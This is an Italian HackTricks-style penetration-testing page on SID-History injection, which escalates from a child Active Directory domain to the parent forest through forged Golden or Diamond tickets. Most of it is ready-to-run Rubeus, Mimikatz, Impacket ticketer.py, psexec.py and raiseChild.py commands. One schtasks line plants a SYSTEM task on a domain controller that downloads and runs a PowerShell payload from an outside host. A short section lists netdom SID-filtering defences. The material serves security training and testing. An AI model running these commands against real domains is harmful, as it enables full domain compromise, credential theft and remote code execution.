# <span class="translation-source-anchor" id="sid-history-injection"></span>Iniezione della SID-History

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sid-history-injection-attack"></span>Attacco di iniezione della cronologia SID

L'obiettivo dell'**attacco di iniezione della cronologia SID** è agevolare la **migrazione degli utenti tra domini** , garantendo al contempo l'accesso continuativo alle risorse del dominio precedente. Questo si ottiene **inserendo il precedente identificatore di sicurezza (SID) dell'utente nella cronologia SID** del suo nuovo account. È importante notare che questo processo può essere manipolato per concedere accessi non autorizzati, aggiungendo alla cronologia SID il SID di un gruppo con privilegi elevati (come Enterprise Admins o Domain Admins) del dominio padre. Questo sfruttamento consente di accedere a tutte le risorse del dominio padre.<sup>[[1]](#references)[[2]](#references)</sup>

Esistono due metodi per eseguire questo attacco: creare un **Golden Ticket** oppure un **Diamond Ticket**.

Per individuare il SID del gruppo **"Enterprise Admins"** , occorre prima trovare il SID del dominio radice. Una volta identificato, il SID del gruppo Enterprise Admins può essere costruito aggiungendo `-519` al SID del dominio radice. Ad esempio, se il SID del dominio radice è `S-1-5-21-280534878-1496970234-700767426`, il SID risultante per il gruppo "Enterprise Admins" sarebbe `S-1-5-21-280534878-1496970234-700767426-519`.<sup>[[1]](#references)</sup>

Si può anche usare il gruppo **Domain Admins** , il cui SID termina con **512**.

Un altro modo per trovare il SID di un gruppo dell'altro dominio (ad esempio "Domain Admins") è usare:

```bash
Get-DomainGroup -Identity "Domain Admins" -Domain parent.io -Properties ObjectSid
```


> [!WARNING]
> Nota: è possibile disabilitare la cronologia SID in una relazione di trust, impedendo così il successo di questo attacco.

Secondo la [**documentazione**](https://technet.microsoft.com/library/cc835085.aspx):<sup>[[3]](#references)</sup>
- **Disabilitare SIDHistory nei trust tra foreste** usando lo strumento netdom (`netdom trust /domain: /EnableSIDHistory:no on the domain controller`)
- **Applicare l'isolamento tramite filtro SID ai trust esterni** usando lo strumento netdom (`netdom trust /domain: /quarantine:yes on the domain controller`)
- **Applicare il filtro SID ai trust di dominio all'interno di una singola foresta** è sconsigliato, poiché si tratta di una configurazione non supportata che può causare problemi. Se un dominio all'interno di una foresta non è affidabile, non dovrebbe far parte della foresta. In questo caso, è necessario innanzitutto separare i domini attendibili da quelli non attendibili in foreste distinte, così da poter applicare il filtro SID a un trust tra foreste.

Consulta questo articolo per ulteriori informazioni su come aggirare questa protezione: [**https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4**](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="diamond-ticket-rubeus--krbtgt-aes256"></span>Ticket diamante (Rubeus + KRBTGT-AES256)

L'ultima volta che ci ho provato, ho dovuto aggiungere l'argomento **`/ldap`**.

```bash
# Use the /sids param
Rubeus.exe diamond /tgtdeleg /ticketuser:Administrator /ticketuserid:500 /groups:512 /sids:S-1-5-21-378720957-2217973887-3501892633-512 /krbkey:390b2fdb13cc820d73ecf2dadddd4c9d76425d4c2156b89ac551efb9d591a8aa /nowrap /ldap

# Or a ptt with a golden ticket
## The /ldap command will get the details from the LDAP (so you don't need to put the SID)
## The /printcmd option will print the complete command if later you want to generate a token offline
Rubeus.exe golden /rc4:<krbtgt hash> /domain:<child_domain> /sid:<child_domain_sid>  /sids:<parent_domain_sid>-519 /user:Administrator /ptt /ldap /nowrap /printcmd

#e.g.

execute-assembly ../SharpCollection/Rubeus.exe golden /user:Administrator /domain:current.domain.local /sid:S-1-21-19375142345-528315377-138571287 /rc4:12861032628c1c32c012836520fc7123 /sids:S-1-5-21-2318540928-39816350-2043127614-519 /ptt /ldap /nowrap /printcmd

# You can use "Administrator" as username or any other string
```

### <span class="translation-source-anchor" id="golden-ticket-mimikatz-with-krbtgt-aes256"></span>Golden Ticket (Mimikatz) con KRBTGT-AES256

```bash
mimikatz.exe "kerberos::golden /user:Administrator /domain:<current_domain> /sid:<current_domain_sid> /sids:<victim_domain_sid_of_group> /aes256:<krbtgt_aes256> /startoffset:-10 /endin:600 /renewmax:10080 /ticket:ticket.kirbi" "exit"

/user is the username to impersonate (could be anything)
/domain is the current domain.
/sid is the current domain SID.
/sids is the SID of the target group to add ourselves to.
/aes256 is the AES256 key of the current domain's krbtgt account.
--> You could also use /krbtgt:<HTML of krbtgt> instead of the "/aes256" option
/startoffset sets the start time of the ticket to 10 mins before the current time.
/endin sets the expiry date for the ticket to 60 mins.
/renewmax sets how long the ticket can be valid for if renewed.

# The previous command will generate a file called ticket.kirbi
# Just loading you can perform a dcsync attack agains the domain
```

Per ulteriori informazioni sui Golden Ticket, consulta:


{{#ref}}
golden-ticket.md
{{#endref}}


Per maggiori informazioni sui ticket Diamond, consultare:


{{#ref}}
diamond-ticket.md
{{#endref}}

```bash
.\asktgs.exe C:\AD\Tools\kekeo_old\trust_tkt.kirbi CIFS/mcorp-dc.moneycorp.local
.\kirbikator.exe lsa .\CIFS.mcorpdc.moneycorp.local.kirbi
ls \\mcorp-dc.moneycorp.local\c$
```

Eseguire l'escalation a DA del dominio radice o ad amministratore Enterprise usando l'hash KRBTGT del dominio compromesso:

```bash
Invoke-Mimikatz -Command '"kerberos::golden /user:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-211874506631-3219952063-538504511 /sids:S-1-5-21-280534878-1496970234700767426-519 /krbtgt:ff46a9d8bd66c6efd77603da26796f35 /ticket:C:\AD\Tools\krbtgt_tkt.kirbi"'

Invoke-Mimikatz -Command '"kerberos::ptt C:\AD\Tools\krbtgt_tkt.kirbi"'

gwmi -class win32_operatingsystem -ComputerName mcorpdc.moneycorp.local

schtasks /create /S mcorp-dc.moneycorp.local /SC Weekely /RU "NT Authority\SYSTEM" /TN "STCheck114" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1''')'"

schtasks /Run /S mcorp-dc.moneycorp.local /TN "STCheck114"
```

Con i permessi ottenuti tramite l'attacco è possibile, ad esempio, eseguire un attacco DCSync nel nuovo dominio:


{{#ref}}
dcsync.md
{{#endref}}

### <span class="translation-source-anchor" id="from-linux"></span>Da Linux

#### <span class="translation-source-anchor" id="manual-with-ticketerpy"></span>Manualmente con [ticketer.py](https://github.com/SecureAuthCorp/impacket/blob/master/examples/ticketer.py)

```bash
# This is for an attack from child to root domain
# Get child domain SID
lookupsid.py <child_domain>/username@10.10.10.10 | grep "Domain SID"
# Get root domain SID
lookupsid.py <child_domain>/username@10.10.10.10 | grep -B20 "Enterprise Admins" | grep "Domain SID"

# Generate golden ticket
ticketer.py -nthash <krbtgt_hash> -domain <child_domain> -domain-sid <child_domain_sid> -extra-sid <root_domain_sid> Administrator

# NOTE THAT THE USERNAME ADMINISTRATOR COULD BE ACTUALLY ANYTHING
# JUST USE THE SAME USERNAME IN THE NEXT STEPS

# Load ticket
export KRB5CCNAME=hacker.ccache

# psexec in domain controller of root
psexec.py <child_domain>/Administrator@dc.root.local -k -no-pass -target-ip 10.10.10.10
```

#### <span class="translation-source-anchor" id="automatic-using-raisechildpy"></span>Automaticamente usando [raiseChild.py](https://github.com/SecureAuthCorp/impacket/blob/master/examples/raiseChild.py)

Si tratta di uno script Impacket che **automatizza l'escalation dal dominio figlio al dominio padre**. Lo script richiede:

- Controller di dominio di destinazione
- Credenziali di un utente amministratore nel dominio figlio

Il flusso è il seguente:

- Ottiene il SID del gruppo Enterprise Admins del dominio padre
- Recupera l'hash dell'account KRBTGT nel dominio figlio
- Crea un Golden Ticket
- Accede al dominio padre
- Recupera le credenziali dell'account Administrator nel dominio padre
- Se viene specificata l'opzione `target-exec`, esegue l'autenticazione al controller di dominio del dominio padre tramite Psexec.

```bash
raiseChild.py -target-exec 10.10.10.10 <child_domain>/username
```

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Persistenza furtiva in Active Directory #14: SID History - adsecurity.org](https://adsecurity.org/?p=1772)
- [2] [Che cos'è un identificatore di sicurezza (SID)? - SentinelOne](https://www.sentinelone.com/blog/windows-sid-history-injection-exposure-blog/)
- [3] [Considerazioni sulla sicurezza dei trust - Microsoft TechNet](https://technet.microsoft.com/library/cc835085.aspx)
- [4] [itm8.com - Filtro SID come confine di sicurezza tra domini, parte 4](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)

{{#include ../../banners/hacktricks-training.md}}

